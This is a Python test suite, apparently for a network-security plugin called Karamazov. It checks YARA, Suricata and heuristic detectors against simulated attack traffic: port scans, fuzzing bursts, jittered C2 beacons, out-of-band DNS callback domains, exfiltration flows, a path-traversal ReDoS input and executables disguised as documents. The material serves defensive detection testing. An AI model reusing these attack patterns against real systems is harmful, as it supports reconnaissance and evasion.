        self.assertIn("Karamazov_Webshell_ASP_JSP_Eval_Exec", yara_text)
        self.assertIn("/JS", yara_text)
        if _yara_ext is not None:
            compiled = _yara_ext.compile(filepath=str(YARA_RULES_PATH))
            for sample in (php_sys, php_eval, asp_eval, jsp_exec, syscall_pe, pdf_js):
                self.assertTrue(compiled.match(data=sample), f"YARA missed sample {sample[:32]!r}")

        # 5. Benign controls must stay clean
        benign_php = b"<?php echo htmlspecialchars($username, ENT_QUOTES, 'UTF-8'); ?>"
        benign_pe = _build_synthetic_pe(b"Hello benign helper\n" * 40, extra_imports=b"\x00printf\x00exit\x00")
        benign_pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF\n"
        benign_ps1 = b'Write-Output "System maintenance check complete."'
        for name, payload, mime in (
            ("index.php", benign_php, "text/plain"),
            ("hello.exe", benign_pe, "application/octet-stream"),
            ("manual.pdf", benign_pdf, "application/pdf"),
            ("check.ps1", benign_ps1, "text/plain"),
        ):
            self.assertFalse(scanner.scan_bytes(payload, filename=name, declared_mime=mime).malicious)

    def test_03_behavioral_heuristics_ttps_and_benign_controls(self) -> None:
        eng = HeuristicEngine(
            detectors=HeuristicDetectors(configured_dns_ips={"198.51.100.53"}),
            responder=GraduatedResponder(enforcer_sender=lambda _: {"ok": True}, syslog_sender=lambda *_: None),
        )

        # 1. nmap-style port scan (>= 15 unique dst ports in 60s)
        nmap_hits = []
        for p in range(20, 40):
            nmap_hits.extend(
                eng.process_event(
                    {
                        "ts": 1000.0 + (p - 20) * 0.2,
                        "event_type": "flow",
                        "src_ip": "172.16.20.10",
                        "dst_ip": "172.16.30.20",
                        "dst_port": p,
                        "proto": "TCP",
                        "vlan_zone": "LAB",
                    }
                )
            )
        self.assertTrue(any(f.detector == "lateral_recon" for f in nmap_hits))

        # 2. ffuf 404 burst (>= 15 404s in 60s) + offensive scanner UA
        ffuf_hits = []
        for i in range(16):
            ffuf_hits.extend(
                eng.process_event(
                    {
                        "ts": 2000.0 + i * 0.5,
                        "event_type": "http",
                        "src_ip": "172.16.20.11",
                        "dst_ip": "203.0.113.20",
                        "dst_port": 443,
                        "proto": "TCP",
                        "vlan_zone": "LAB",
                        "http_status": 404,
                        "user_agent": "Mozilla/5.0",
                    }
                )
            )
        self.assertTrue(any(f.detector == "lateral_recon" for f in ffuf_hits))

        ua_hits = eng.process_event(
            {
                "ts": 2050.0,
                "event_type": "http",
                "src_ip": "172.16.20.12",
                "dst_ip": "203.0.113.21",
                "dst_port": 80,
                "proto": "TCP",
                "vlan_zone": "LAB",
                "user_agent": "Fuzz Faster U Fool v2.1.0",
            }
        )
        self.assertTrue(any(f.detector == "lateral_recon" for f in ua_hits))

        # Benign browsing 404s (< 15) must stay clean
        benign_404 = []
        for i in range(4):
            benign_404.extend(
                eng.process_event(
                    {
                        "ts": 2100.0 + i * 2.0,
                        "event_type": "http",
                        "src_ip": "172.16.20.99",
                        "dst_ip": "198.51.100.10",
                        "dst_port": 443,
                        "proto": "TCP",
                        "vlan_zone": "LAB",
                        "http_status": 404,
                        "user_agent": "Mozilla/5.0",
                    }
                )
            )
        self.assertFalse(benign_404)

        # 3. C2 beacon with about 20% jitter
        jitter_hits = []
        intervals = [30 * s for s in (8.0, 12.0, 8.2, 11.8, 7.9, 12.1, 8.1, 11.9, 8.0, 12.0, 8.1, 11.9)]
        t_cur = 3000.0
        for dt in intervals:
            t_cur += dt
            jitter_hits.extend(
                eng.process_event(
                    {
                        "ts": t_cur,
                        "event_type": "flow",
                        "src_ip": "172.16.20.13",
                        "dst_ip": "203.0.113.30",
                        "dst_port": 443,
                        "proto": "TCP",
                        "vlan_zone": "LAB",
                        "bytes_out": 256,
                    }
                )
            )
        self.assertTrue(any(f.detector == "c2_beacon" for f in jitter_hits))

        # 4. dnslog short pure-hex OOB labels
        for oob_dom in ("deadbeef01234567.dnslog.cn", "0123456789abcdef.oast.fun", "abcdef0123456789.interact.sh"):
            dns_hits = eng.process_event(
                {
                    "ts": 4000.0,
                    "event_type": "dns",
                    "src_ip": "172.16.20.14",
                    "dst_ip": "198.51.100.53",
                    "dst_port": 53,
                    "proto": "UDP",
                    "vlan_zone": "LAB",
                    "dns_query": oob_dom,
                }
            )
            self.assertTrue(any(f.detector == "dga_dns_tunnel" for f in dns_hits), f"Missed OOB {oob_dom}")

        # 5. LAB exfil asymmetry
        exfil_hits = eng.process_event(
            {
                "ts": 8000.0,
                "event_type": "flow",
                "src_ip": "172.16.20.15",
                "dst_ip": "203.0.113.40",
                "dst_port": 443,
                "proto": "TCP",
                "vlan_zone": "LAB",
                "bytes_out": 25 * 1024 * 1024,
                "bytes_in": 64 * 1024,
            }
        )
        self.assertTrue(any(f.detector == "exfil_asymmetry" for f in exfil_hits))

        # 6. Direct-IP DoH (1.1.1.1 / 8.8.8.8 / 9.9.9.9 with /dns-query)
        for doh_ip in ("1.1.1.1", "8.8.8.8", "9.9.9.9"):
            doh_hits = eng.process_event(
                {
                    "ts": 6000.0,
                    "event_type": "http",
                    "src_ip": "172.16.20.16",
                    "dst_ip": doh_ip,
                    "dst_port": 443,
                    "proto": "TCP",
                    "vlan_zone": "LAB",
                    "http_uri": f"https://{doh_ip}/dns-query?dns=AAABAAAB",
                }
            )
            self.assertTrue(any(f.detector == "rogue_doh_dot" for f in doh_hits), f"Missed DoH {doh_ip}")

    def test_04_redos_latency_bounds_and_wscript_shell_no_fp(self) -> None:
        # 1. ICAP REQMOD path-traversal regex must stay linear on 240 KiB of repeated ....//
        evil_trav_hdr = b"GET /" + (b"....//" * 40000) + b"index.html HTTP/1.1\r\nHost: example.com\r\n\r\n"
        t0 = time.perf_counter()
        res_trav = detect_reqmod_exploit(evil_trav_hdr, b"")
        icap_elapsed = time.perf_counter() - t0
        self.assertIsNone(res_trav)
        self.assertLess(icap_elapsed, 0.5, f"ICAP REQMOD ReDoS regression: {icap_elapsed:.3f}s")

        # 2. file_heuristics _WEBSHELL_PATTERNS must stay linear on 1 MiB of b'<?' * 500000
        evil_php_tags = b"<?" * 500000
        t1 = time.perf_counter()
        rep_tags = analyze_bytes(evil_php_tags, filename="benign.txt")
        av_elapsed = time.perf_counter() - t1
        self.assertLess(rep_tags.score, 75)
        self.assertLess(av_elapsed, 0.5, f"file_heuristics ReDoS regression: {av_elapsed:.3f}s")

        # 3. Bare "WScript.Shell" in documentation / plain text must not trigger webshell FP
        plain_doc = b"Security note: administrators often audit WScript.Shell usage in legacy scripts."
        rep_doc = analyze_bytes(plain_doc, filename="notes.txt", declared_mime="text/plain")
        self.assertLess(rep_doc.score, 75)
        scanner = PipelineScanner(yara_rules_path=YARA_RULES_PATH if _yara_ext is not None else None)
        self.assertFalse(scanner.scan_bytes(plain_doc, filename="notes.txt", declared_mime="text/plain").malicious)
        if _yara_ext is not None:
            compiled = _yara_ext.compile(filepath=str(YARA_RULES_PATH))
            self.assertEqual(compiled.match(data=plain_doc), [])
            self.assertEqual(compiled.match(data=YARA_RULES_PATH.read_bytes()), [])


class TestRound2Hardening(unittest.TestCase):
    """Regression proofs for Round-2 upgrades (PR #15): automated recon, receipts, Zero-MITM, MPM, custom.yar, snapshots, docs."""

    TEMPLATES_DIR = SRC_ROOT / "opnsense" / "service" / "templates" / "OPNsense" / "Karamazov"
    ACTIONS_CONF = SRC_ROOT / "opnsense" / "service" / "conf" / "actions.d" / "actions_karamazov.conf"

    def test_01_automated_recon_multi_ja4_slow_scan_and_benign_control(self) -> None:
        from detectors import compute_evidence_hash

        det = HeuristicDetectors()

        # Positive A: Multi-stack JA4 switching (>= 3 distinct JA4 in 5m) + >= 8 distinct 403/404 URIs in 15m
        ja4_stacks = [
            "t13d1516h2_8daaf6152771_e5627efa2ab1",
            "t13d190900_9dc949149365_97f8aa674fd9",
            "t13d131200_f57a46bbacb6_631c0f82c123",
        ]
        multi_hits = []
        for i in range(8):
            multi_hits.extend(
                det.process_event(
                    {
                        "ts": 1000.0 + i * 25.0,
                        "event_type": "http",
                        "src_ip": "172.16.20.71",
                        "dst_ip": "203.0.113.71",
                        "dst_port": 443,
                        "proto": "TCP",
                        "vlan_zone": "LAB",
                        "ja4": ja4_stacks[i % 3],
                        "http_status": 404 if i % 2 == 0 else 403,
                        "http_uri": f"/api/v1/probe_{i}?rand={i}",
                    }
                )
            )
        multi = [f for f in multi_hits if f.detector == "automated_recon"]
        self.assertTrue(multi, "Multi-JA4 + 403/404 recon was not detected")
        finding = multi[-1]
        self.assertEqual(finding.mitre_id, "T1595.002")
        self.assertGreaterEqual(finding.score, 84)
        self.assertTrue(finding.evidence_snippet)
        self.assertLessEqual(len(finding.evidence_snippet), 256)
        self.assertRegex(finding.evidence_hash, r"^[a-f0-9]{64}$")
        self.assertEqual(
            finding.evidence_hash,
            compute_evidence_hash(
                finding.detector,
                finding.src_ip,
                finding.dst_ip,
                finding.vlan_zone,
                finding.score,
                finding.mitre_id,
                finding.evidence_snippet,
            ),
        )

        # Positive B: Slow/low 403/404 recon (>= 25 distinct URIs spread across 12 min, single JA4)
        slow_hits = []
        for i in range(25):
            slow_hits.extend(
                det.process_event(
                    {
                        "ts": 5000.0 + i * 30.0,
                        "event_type": "http",
                        "src_ip": "172.16.20.72",
                        "dst_ip": "203.0.113.72",
                        "dst_port": 443,
                        "proto": "TCP",
                        "vlan_zone": "LAB",
                        "ja4": ja4_stacks[0],
                        "http_status": 404,
                        "http_uri": f"/hidden/item_{i}",
                    }
                )
            )
        slow = [f for f in slow_hits if f.detector == "automated_recon"]
        self.assertTrue(slow, "Slow/low 25-URI 404 scan over 15m was not detected")
        self.assertGreaterEqual(slow[-1].score, 78)

        # Negative control: Benign single-JA4 browser hitting 6 distinct 404s stays clean
        benign_hits = []
        for i in range(6):
            benign_hits.extend(
                det.process_event(
                    {
                        "ts": 9000.0 + i * 20.0,
                        "event_type": "http",
                        "src_ip": "172.16.20.73",
                        "dst_ip": "198.51.100.73",
                        "dst_port": 443,
                        "proto": "TCP",
                        "vlan_zone": "LAB",
                        "ja4": ja4_stacks[0],
                        "http_status": 404,
                        "http_uri": f"/assets/missing_{i}.png",
                    }
                )
            )
        self.assertFalse([f for f in benign_hits if f.detector == "automated_recon"])

        # Regression: Benign TLS-only flood across >max_tracked_hosts must NOT evict tracked 404 attacker
        det_small = HeuristicDetectors(max_tracked_hosts=16)
        attacker_ip = "172.16.20.200"
        for i in range(24):
            det_small.process_event(
                {
                    "ts": 10000.0 + i * 5.0,
                    "event_type": "http",
                    "src_ip": attacker_ip,
                    "dst_ip": "203.0.113.80",
                    "dst_port": 443,
                    "proto": "TCP",
                    "vlan_zone": "LAB",
                    "http_status": 404,
                    "http_uri": f"/secret_{i}",
                }
            )
        # Flood 32 benign hosts with TLS-only JA4 events (no 403/404)
        for h in range(32):
            det_small.process_event(
                {
                    "ts": 10200.0 + h,
                    "event_type": "tls",
                    "src_ip": f"172.16.21.{h + 1}",
                    "dst_ip": "198.51.100.80",
                    "dst_port": 443,
                    "proto": "TCP",
                    "vlan_zone": "LAB",
                    "ja4": ja4_stacks[0],
                }
            )
        # 25th 404 from attacker must still trigger automated_recon (not evicted by TLS-only flood)
        final_hits = det_small.process_event(
            {
                "ts": 10250.0,
                "event_type": "http",
                "src_ip": attacker_ip,
                "dst_ip": "203.0.113.80",
                "dst_port": 443,
                "proto": "TCP",
                "vlan_zone": "LAB",
                "http_status": 404,
                "http_uri": "/secret_24",
            }
        )
        self.assertTrue(any(f.detector == "automated_recon" for f in final_hits))
        # Verify compact 8-byte URI keys and 64-entry per-host cap
        uri_map = det_small._automated_4xx_uri_windows[attacker_ip]
        self.assertTrue(all(isinstance(k, bytes) and len(k) == 8 for k in uri_map.keys()))
        for extra in range(80):
            det_small.process_event(
                {
                    "ts": 10300.0 + extra,
                    "event_type": "http",
                    "src_ip": attacker_ip,
                    "dst_ip": "203.0.113.80",
                    "dst_port": 443,
                    "proto": "TCP",
                    "vlan_zone": "LAB",
                    "http_status": 404,
                    "http_uri": f"/overflow_{extra}",
                }
            )
        self.assertLessEqual(len(det_small._automated_4xx_uri_windows[attacker_ip]), 64)

        # Regression: Lone UTF-16 surrogates in Finding / compute_evidence_hash must never raise UnicodeEncodeError
        from detectors import Finding, sanitize_telemetry_text

        cleaned = sanitize_telemetry_text("bad\udce2text")
        self.assertEqual(cleaned, "badtext")
        surr_finding = Finding(
            detector="automated_recon\udce2",
            mitre_id="T1595.002",
            score=80,
            src_ip="172.16.20.99",
            dst_ip="203.0.113.99",
            dst_port=443,
            proto="TCP",
            vlan_zone="LAB",
            sni="evil\udce2.example",
            ja4="",
            summary="Surrogate \udce2 payload",
            ts=11000.0,
            evidence_snippet="snippet\udce2value",
        )
        self.assertRegex(surr_finding.evidence_hash, r"^[a-f0-9]{64}$")
        self.assertRegex(
            compute_evidence_hash("det", "1.1.1.1", "2.2.2.2", "LAB", 80, "T1595", "raw\udce2str"),
            r"^[a-f0-9]{64}$",
        )

    def test_02_evidence_receipts_legacy_migration_and_query_db(self) -> None:
        from detectors import Finding

        query_db = _load_module("query_db_r2_mod", SCRIPTS_DIR / "query_db.py")
        with tempfile.TemporaryDirectory() as tmpdir:
            db_path = Path(tmpdir) / "legacy_karamazov.db"
            # Build a legacy SQLite DB without evidence_snippet / evidence_hash columns
            conn = sqlite3.connect(str(db_path))
            conn.execute(
                """
                CREATE TABLE findings (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    ts REAL NOT NULL,
                    detector TEXT NOT NULL,
                    mitre_id TEXT NOT NULL,
                    score INTEGER NOT NULL,
                    src_ip TEXT NOT NULL,
                    dst_ip TEXT NOT NULL,
                    dst_port INTEGER NOT NULL,
                    proto TEXT NOT NULL,
                    vlan_zone TEXT NOT NULL,
                    sni TEXT NOT NULL,
                    ja4 TEXT NOT NULL,
                    summary TEXT NOT NULL,
                    action TEXT NOT NULL,
                    evidence_json TEXT NOT NULL
                );
                """
            )
            conn.execute(
                """
                INSERT INTO findings (
                    ts, detector, mitre_id, score, src_ip, dst_ip, dst_port,
                    proto, vlan_zone, sni, ja4, summary, action, evidence_json
                ) VALUES (1700000001.0, 'c2_beacon', 'T1071.001', 80, '172.16.20.1',
                          '203.0.113.1', 443, 'TCP', 'LAB', 'old.example', '', 'legacy row', 'alert', '{}');
                """
            )
            conn.commit()
            conn.close()

            # query_db must safely read unmigrated legacy DB without OperationalError
            pre_mig = query_db.query_events(db_path, limit=10)
            self.assertTrue(pre_mig["ok"])
            self.assertEqual(len(pre_mig["items"]), 1)
            self.assertEqual(pre_mig["items"][0]["evidence_snippet"], "")
            self.assertEqual(pre_mig["items"][0]["evidence_hash"], "")

            # Opening TelemetryDB must migrate the schema via PRAGMA table_info + ALTER TABLE
            db = TelemetryDB(db_path=db_path)
            try:
                finding = Finding(
                    ts=1700000050.0,
                    detector="automated_recon",
                    mitre_id="T1595.002",
                    score=86,
                    src_ip="172.16.20.55",
                    dst_ip="203.0.113.55",
                    dst_port=443,
                    proto="TCP",
                    vlan_zone="LAB",
                    sni="target.example",
                    ja4="t13d1516h2_8daaf6152771_e5627efa2ab1",
                    summary="Multi-stack automated recon",
                    evidence_snippet="TA0043/T1595.002 src=172.16.20.55 ja4_5m=3 uris_15m=9",
                )
                db.insert_finding(finding, action="ban_short")
                recent = recent_findings(db, limit=5)
            finally:
                db.close()

            self.assertEqual(len(recent), 2)
            self.assertEqual(recent[0]["evidence_snippet"], finding.evidence_snippet)
            self.assertEqual(recent[0]["evidence_hash"], finding.evidence_hash)

            # Verify query_db events and query_stream_once return non-empty evidence_snippet & evidence_hash
            ev_out = query_db.query_events(db_path, limit=10)
            self.assertEqual(len(ev_out["items"]), 2)
            newest = ev_out["items"][0]
            self.assertEqual(newest["evidence_snippet"], finding.evidence_snippet)
            self.assertEqual(newest["evidence_hash"], finding.evidence_hash)

            stream_out = query_db.query_stream_once(db_path, since_id=1, limit=10)
            self.assertEqual(len(stream_out["items"]), 1)
            self.assertEqual(stream_out["items"][0]["evidence_hash"], finding.evidence_hash)

    def test_03_executable_masquerade_zero_mitm_blocking(self) -> None:
        scanner = PipelineScanner()
        benign_pe = _build_synthetic_pe(b"Benign helper payload\n" * 32, extra_imports=b"\x00printf\x00exit\x00")
        benign_elf = b"\x7fELF\x02\x01\x01" + (b"\x00" * 57) + (b"hello world\n" * 16)

        # Positive A: PE masquerading as invoice.pdf -> score >= 85 and malicious verdict
        rep_pe_pdf = analyze_bytes(benign_pe, filename="invoice.pdf", declared_mime="application/pdf")
        self.assertGreaterEqual(rep_pe_pdf.score, 85)
        self.assertIn("executable_masquerade", rep_pe_pdf.reasons)
        self.assertIn("mime_extension_masquerade", rep_pe_pdf.reasons)
        self.assertTrue(scanner.scan_bytes(benign_pe, filename="invoice.pdf", declared_mime="application/pdf").malicious)

        # Positive B: ELF masquerading as photo.jpg -> score >= 85 and malicious verdict
        rep_elf_jpg = analyze_bytes(benign_elf, filename="photo.jpg", declared_mime="image/jpeg")
        self.assertGreaterEqual(rep_elf_jpg.score, 85)
        self.assertIn("executable_masquerade", rep_elf_jpg.reasons)
        self.assertTrue(scanner.scan_bytes(benign_elf, filename="photo.jpg", declared_mime="image/jpeg").malicious)

        # Negative control: Normal .exe / .elf binaries stay unaffected
        rep_pe_ok = analyze_bytes(benign_pe, filename="hello.exe", declared_mime="application/octet-stream")
        self.assertNotIn("executable_masquerade", rep_pe_ok.reasons)
        self.assertLess(rep_pe_ok.score, 75)
        self.assertFalse(scanner.scan_bytes(benign_pe, filename="hello.exe", declared_mime="application/octet-stream").malicious)

        rep_elf_ok = analyze_bytes(benign_elf, filename="tool.elf", declared_mime="application/octet-stream")
        self.assertNotIn("executable_masquerade", rep_elf_ok.reasons)
        self.assertLess(rep_elf_ok.score, 75)
        self.assertFalse(scanner.scan_bytes(benign_elf, filename="tool.elf", declared_mime="application/octet-stream").malicious)

        # Regression: Plain-text .csv / .txt starting with "MZ" must NOT false-positive as PE masquerade
        mz_csv = b"MZ,item,qty\n1,apple,5\n2,orange,8\n"
        rep_csv = analyze_bytes(mz_csv, filename="inventory.csv", declared_mime="text/csv")
        self.assertEqual(rep_csv.detected_type, "text")
        self.assertEqual(rep_csv.score, 0)
        self.assertNotIn("executable_masquerade", rep_csv.reasons)
        self.assertFalse(scanner.scan_bytes(mz_csv, filename="inventory.csv", declared_mime="text/csv").malicious)

        mz_long_txt = b"MZ is the initials of our lead network engineer in the Q4 audit report.\n" * 3
        rep_txt = analyze_bytes(mz_long_txt, filename="notes.txt", declared_mime="text/plain")
        self.assertEqual(rep_txt.detected_type, "text")
        self.assertEqual(rep_txt.score, 0)
        self.assertNotIn("executable_masquerade", rep_txt.reasons)
        self.assertFalse(scanner.scan_bytes(mz_long_txt, filename="notes.txt", declared_mime="text/plain").malicious)

    def test_04_suricata_mpm_prefilters_filestore_and_unique_sids(self) -> None:
        suri_text = SURI_RULES_PATH.read_text(encoding="utf-8")
        validated = update_feeds.validate_suricata_rule_syntax(suri_text)
        self.assertGreaterEqual(len(validated), 65)

        def _content_decoded_len(raw_content: str) -> int:
            # Convert |XX YY| hex runs to byte counts plus literal characters
            total = 0
            idx = 0
            while idx < len(raw_content):
                if raw_content[idx] == "|":
                    end = raw_content.find("|", idx + 1)
                    if end != -1:
                        hex_bytes = raw_content[idx + 1 : end].split()
                        total += len(hex_bytes)
                        idx = end + 1
                        continue
                total += 1
                idx += 1
            return total

        seen_sids: list[int] = []
        pcre_count = 0
        for line in validated:
            sid_m = re.search(r"\bsid\s*:\s*(\d+)\s*;", line)
            self.assertIsNotNone(sid_m, f"Missing SID in rule: {line}")
            seen_sids.append(int(sid_m.group(1)))
            if re.search(r"\bpcre\s*:", line):
                pcre_count += 1
                contents = re.findall(r'\bcontent\s*:\s*"([^"]*)"', line)
                self.assertTrue(
                    contents,
                    f"Suricata rule with pcre: is missing hardware MPM content: prefilter: {line}",
                )
                max_len = max(_content_decoded_len(c) for c in contents)
                self.assertGreaterEqual(
                    max_len,
                    2,
                    f"Suricata rule with pcre: uses a 1-byte content: prefilter ({contents!r}): {line}",
                )

        self.assertGreaterEqual(pcre_count, 20)
        self.assertEqual(len(seen_sids), len(set(seen_sids)), "Duplicate SIDs found in karamazov-custom.rules")
        self.assertEqual(seen_sids, list(range(9100001, 9100001 + len(seen_sids))))

        # Verify SID 9100057 uses http.uri.raw before libhtp decoding and allows %2f
        sid57 = [r for r in validated if "sid:9100057;" in r]
        self.assertEqual(len(sid57), 1)
        self.assertIn("http.uri.raw;", sid57[0])
        self.assertIn("%2f", sid57[0])

        # Verify SID 9100013 (.zip) and 9100063 (.mov) use pure 4-byte endswith content without PCRE
        sid13 = [r for r in validated if "sid:9100013;" in r][0]
        sid63 = [r for r in validated if "sid:9100063;" in r][0]
        self.assertIn('content:".zip"; nocase; endswith;', sid13)
        self.assertNotIn("pcre:", sid13)
        self.assertIn('content:".mov"; nocase; endswith;', sid63)
        self.assertNotIn("pcre:", sid63)

        # Verify plain-HTTP script/webshell filestore rules SID 9100040-9100045
        for sid in range(9100040, 9100046):
            matching = [r for r in validated if f"sid:{sid};" in r]
            self.assertEqual(len(matching), 1, f"Missing filestore rule SID {sid}")
            self.assertIn("filestore:to_client,file;", matching[0])

    def test_05_custom_yara_template_compile_and_karamazovctl_validate(self) -> None:
        targets_txt = (self.TEMPLATES_DIR / "+TARGETS").read_text(encoding="utf-8")
        self.assertIn("karamazov-custom.yar:/usr/local/etc/karamazov/custom.yar", targets_txt)
        tpl_txt = (self.TEMPLATES_DIR / "karamazov-custom.yar").read_text(encoding="utf-8")
        self.assertIn("OPNsense.Karamazov.antivirus.customYaraRules", tpl_txt)

        karamazovctl = _load_module("karamazovctl_r2_yara_mod", SCRIPTS_DIR / "karamazovctl.py")
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)
            manifest_path = tmp / "feeds.json"
            manifest_path.write_text(json.dumps({"feeds": []}), encoding="utf-8")
            feeds_dir = tmp / "feeds"
            clam_dir = tmp / "clamav"
            stage_root = tmp / "staging"
            rules_dir = tmp / "rules.d"
            prot_path = tmp / "protected-nets.conf"
            prot_path.write_text("127.0.0.0/8\n", encoding="utf-8")

            custom_yar = tmp / "custom.yar"
            custom_yar.write_text(
                'rule Custom_Marker_Test {\n  strings:\n    $a = "KARAMAZOV_CUSTOM_MARKER"\n  condition:\n    filesize < 1048576 and $a\n}\n',
                encoding="utf-8",
            )

            seen_yar_sources: list[str] = []

            def _fake_cmd(cmd: list[str]):
                if cmd and cmd[0] == "yarac":
                    src_yar = Path(cmd[1])
                    out_yarc = Path(cmd[2])
                    seen_yar_sources.append(src_yar.read_text(encoding="utf-8"))
                    out_yarc.write_bytes(b"YARC_COMPILED_OK")
                return subprocess.CompletedProcess(cmd, 0, "", "")

            updater = update_feeds.FeedUpdater(
                manifest_path=manifest_path,
                feeds_dir=feeds_dir,
                clamav_dir=clam_dir,
                staging_root=stage_root,
                suricata_rules_dir=rules_dir,
                protected_nets_path=prot_path,
                custom_yara_path=custom_yar,
                base_yara_path=None,
                cmd_runner=_fake_cmd,
            )
            res = updater.run()
            self.assertTrue(res.ok, f"FeedUpdater.run failed with custom.yar: {res.errors}")
            self.assertTrue((feeds_dir / "karamazov-compiled.yarc").is_file())
            self.assertTrue(seen_yar_sources and "Custom_Marker_Test" in seen_yar_sources[0])

            # Invalid custom.yar must fail both FeedUpdater and karamazovctl validate
            bad_yar = tmp / "bad_custom.yar"
            bad_yar.write_text('rule Broken_No_Condition { strings: $a = "abcd" ', encoding="utf-8")
            bad_updater = update_feeds.FeedUpdater(
                manifest_path=manifest_path,
                feeds_dir=feeds_dir,
                clamav_dir=clam_dir,
                staging_root=stage_root,
                suricata_rules_dir=rules_dir,
                protected_nets_path=prot_path,
                custom_yara_path=bad_yar,
                base_yara_path=None,
                cmd_runner=_fake_cmd,
            )
            bad_res = bad_updater.run()
            self.assertFalse(bad_res.ok)

            cfg = tmp / "karamazov.json"
            cfg.write_text(
                json.dumps({"general": {"enabled": True, "mode": "monitor", "memoryCapMb": 4096}}),
                encoding="utf-8",
            )
            # Comment-only template output passes karamazovctl validate
            comment_yar = tmp / "comment_only.yar"
            comment_yar.write_text("/* No custom Karamazov YARA rules configured in Web UI. */\n", encoding="utf-8")
            buf_ok = io.StringIO()
            with patch("sys.stdout", buf_ok):
                rc_ok = karamazovctl.main(
                    [
                        "validate",
                        "--config",
                        str(cfg),
                        "--protected-nets",
                        str(prot_path),
                        "--custom-yara",
                        str(comment_yar),
                    ]
                )
            self.assertEqual(rc_ok, 0, buf_ok.getvalue())

            # Invalid custom.yar rejected by karamazovctl validate
            buf_bad = io.StringIO()
            with patch("sys.stdout", buf_bad):
                rc_bad = karamazovctl.main(
                    [
                        "validate",
                        "--config",
                        str(cfg),
                        "--protected-nets",
                        str(prot_path),
                        "--custom-yara",
                        str(bad_yar),
                    ]
                )
            self.assertNotEqual(rc_bad, 0)
            self.assertFalse(json.loads(buf_bad.getvalue())["ok"])

            # Regression: arithmetic division (filesize / 2) > 100 must pass Python YARA lexer
            div_yar = 'rule Div_Op_Valid {\n  strings:\n    $a = "ABCD"\n  condition:\n    $a and (filesize / 2) > 100\n}\n'
            self.assertEqual(update_feeds.validate_yara_source_syntax(div_yar), div_yar)
            div_yar_path = tmp / "div.yar"
            div_yar_path.write_text(div_yar, encoding="utf-8")
            buf_div = io.StringIO()
            with patch("sys.stdout", buf_div):
                rc_div = karamazovctl.main(
                    ["validate", "--config", str(cfg), "--protected-nets", str(prot_path), "--custom-yara", str(div_yar_path)]
                )
            self.assertEqual(rc_div, 0, buf_div.getvalue())

            # Regression: unterminated /* block comment must raise FeedValidationError and fail validate & FeedUpdater
            unclosed_yar = "/* unclosed comment hiding broken syntax\nrule x { condition: true }"
            with self.assertRaises(update_feeds.FeedValidationError):
                update_feeds.strip_yara_comments(unclosed_yar)
            with self.assertRaises(update_feeds.FeedValidationError):
                update_feeds.validate_yara_source_syntax(unclosed_yar)
            unclosed_path = tmp / "unclosed.yar"
            unclosed_path.write_text(unclosed_yar, encoding="utf-8")
            buf_unc = io.StringIO()
            with patch("sys.stdout", buf_unc):
                rc_unc = karamazovctl.main(
                    ["validate", "--config", str(cfg), "--protected-nets", str(prot_path), "--custom-yara", str(unclosed_path)]
                )
            self.assertNotEqual(rc_unc, 0)
            self.assertFalse(json.loads(buf_unc.getvalue())["ok"])

            # Regression: broken/active symlink custom.yar must be rejected before is_file()
            broken_link = tmp / "broken_link.yar"
            orig_is_symlink = Path.is_symlink

            def _fake_is_symlink(self_path: Path) -> bool:
                if self_path == broken_link:
                    return True
                return orig_is_symlink(self_path)

            with patch.object(Path, "is_symlink", _fake_is_symlink):
                sym_errs = karamazovctl._validate_custom_yara(broken_link)
                self.assertTrue(sym_errs and "symlink" in sym_errs[0].lower())
                sym_updater = update_feeds.FeedUpdater(
                    manifest_path=manifest_path,
                    feeds_dir=feeds_dir,
                    clamav_dir=clam_dir,
                    staging_root=stage_root,
                    suricata_rules_dir=rules_dir,
                    protected_nets_path=prot_path,
                    custom_yara_path=broken_link,
                    base_yara_path=None,
                    cmd_runner=_fake_cmd,
                )
                sym_res = sym_updater.run()
                self.assertFalse(sym_res.ok)
                self.assertTrue(any("symlink" in e.lower() for e in sym_res.errors))

    def test_snapshots_of_the_user_outlive_the_automatic_ones(self) -> None:
        ctl = _load_module("karamazovctl_snapshot_order", SCRIPTS_DIR / "karamazovctl.py")
        with tempfile.TemporaryDirectory() as tmp:
            cfg, snaps = Path(tmp) / "config", Path(tmp) / "snapshots"
            cfg.mkdir()
            (cfg / "custom.yar").write_bytes(b"x")
            mine = ctl.create_snapshot(cfg, snaps, name="mine")["snapshot_id"]
            for _ in range(ctl.MAX_SNAPSHOTS + 3):
                newest = ctl.create_snapshot(cfg, snaps, name=ctl.AUTO_LABEL)["snapshot_id"]
            left = {s[1] for s in ctl._collect_valid_snapshots(snaps)}
            self.assertEqual((len(left), {mine, newest} <= left), (ctl.MAX_SNAPSHOTS, True))

    def test_no_more_packet_rules_than_the_program_takes(self) -> None:
        ctl = _load_module("karamazovctl_dpi_rules", SCRIPTS_DIR / "karamazovctl.py")
        header = (REPO_ROOT / "daemon" / "karamazov-dpid" / "policy.h").read_text(encoding="utf-8")
        self.assertIn(f"#define KARAMAZOV_MAX_POLICY_RULES {ctl.MAX_DPI_RULES}u", header)
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "dpi-policy.conf"
            for count, good in ((ctl.MAX_DPI_RULES, True), (ctl.MAX_DPI_RULES + 1, False)):
                path.write_text("alert | * | * | * | a.example | * | *\n" * count, encoding="utf-8")
                self.assertEqual(ctl._validate_dpi_policy(path) == [], good, count)

    def test_a_ban_by_hand_follows_the_setting_for_inside_addresses(self) -> None:
        ctl = _load_module("karamazovctl_inside", SCRIPTS_DIR / "karamazovctl.py")
        with tempfile.TemporaryDirectory() as tmp:
            config = Path(tmp) / "karamazov.json"
            for wanted in (False, True):
                config.write_text(json.dumps({"general": {}, "network": {"internalIsolationOptIn": wanted}}), encoding="utf-8")
                if ctl.allow_internal_from_config(config) != wanted:
                    self.fail("the setting is stored elsewhere")
                with patch.object(ctl, "_handle_ban_or_unban", return_value=(0, {"ok": True})) as call, patch("builtins.print"):
                    ctl.main(["ban", "--ip", "10.9.9.9", "--config", str(config)])
                self.assertEqual(call.call_args.kwargs["allow_internal"], wanted)

    def test_rules_for_files_are_missed_only_where_files_are_scanned(self) -> None:
        checks = _load_module("self_test_lite", SCRIPTS_DIR / "self_test.py")
        with tempfile.TemporaryDirectory() as tmp:
            self.assertIn("Missing compiled YARA bundle", checks._check_feeds_and_yarc(Path(tmp))["errors"][0])
